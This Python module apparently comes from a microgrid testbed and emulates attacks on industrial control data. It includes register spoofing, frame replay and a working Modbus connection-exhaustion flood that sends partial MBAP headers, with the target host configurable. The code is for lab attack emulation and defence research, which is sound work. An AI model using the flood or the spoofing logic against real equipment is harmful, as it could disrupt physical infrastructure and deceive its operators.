"""Lab-only OT attack emulations.

All effects are loopback-bound and rate-capped: MITM rewrites published
registers in-process (proxy emulation), replay freezes frames, and DoS
saturates the local Modbus server's connection pool. Never point these at
real equipment.
"""

import socket
import threading
import time
from typing import Protocol

from backend.engine.engine import TimestepState


class Attack(Protocol):
    name: str

    def start(self) -> None: ...

    def stop(self) -> None: ...

    def is_active(self) -> bool: ...


class MitmSpoofAttack:
    """Rewrites published state on the wire: SOC inflated, PV halved.

    Models an attacker proxy between publisher and server: the physical
    twin stays honest, the observed registers lie.
    """

    name = "mitm_spoof"

    def __init__(self, soc_bias_pct: float = 30.0, pv_scale: float = 0.5):
        self.soc_bias_pct = soc_bias_pct
        self.pv_scale = pv_scale
        self._active = False

    def start(self) -> None:
        self._active = True

    def stop(self) -> None:
        self._active = False

    def is_active(self) -> bool:
        return self._active

    def falsify(self, state: TimestepState) -> TimestepState:
        if not self._active:
            return state
        return state.model_copy(
            update={
                "soc_pct": min(100.0, state.soc_pct + self.soc_bias_pct),
                "pv_kw": state.pv_kw * self.pv_scale,
            }
        )


class ReplayStaleAttack:
    """Replays the first frame seen after start, freezing t_s and SOC."""

    name = "replay_stale"

    def __init__(self):
        self._active = False
        self._frozen: TimestepState | None = None

    def start(self) -> None:
        self._active = True
        self._frozen = None

    def stop(self) -> None:
        self._active = False

    def is_active(self) -> bool:
        return self._active

    def falsify(self, state: TimestepState) -> TimestepState:
        if not self._active:
            return state
        if self._frozen is None:
            self._frozen = state
        return self._frozen


class DosFloodAttack:
    """Saturates the local Modbus server with half-open connections.

    Opens partial-Frame connections (never completed) up to `max_connections`
    at `rate_per_sec`, exhausting the server's pool so legitimate clients
    can no longer connect/read. Loopback-only; capped well above the server
    default (100) to make the effect reliable.
    """

    name = "dos_flood"

    def __init__(
        self,
        host: str = "127.0.0.1",
        port: int | None = None,
        max_connections: int = 105,
        rate_per_sec: float = 100.0,
    ):
        self.host = host
        self.port = port
        self.max_connections = max_connections
        self.rate_per_sec = rate_per_sec
        self._active = False
        self._sockets: list[socket.socket] = []
        self._thread: threading.Thread | None = None

    def start(self) -> None:
        if self.port is None:
            raise ValueError("DosFloodAttack.port must be set before start()")
        if self._active:
            return
        self._active = True
        self._thread = threading.Thread(target=self._flood, daemon=True)
        self._thread.start()

    def _flood(self) -> None:
        while self._active and len(self._sockets) < self.max_connections:
            try:
                s = socket.create_connection((self.host, self.port), timeout=2)
                s.sendall(b"\x00\x01\x00")  # partial MBAP header: framer waits forever
                self._sockets.append(s)
            except OSError:
                pass
            time.sleep(1.0 / self.rate_per_sec)

    def wait_saturated(self, timeout: float = 20.0) -> bool:
        """Block until flood connections reach the server pool limit."""
        deadline = time.time() + timeout
        while time.time() < deadline:
            if len(self._sockets) >= 100:
                return True
            time.sleep(0.02)
        return len(self._sockets) >= 100

    def stop(self) -> None:
        self._active = False
        for s in self._sockets:
            try:
                s.close()
            except OSError:
                pass
        self._sockets = []
        if self._thread is not None:
            self._thread.join(timeout=5)

    def is_active(self) -> bool:
        return self._active
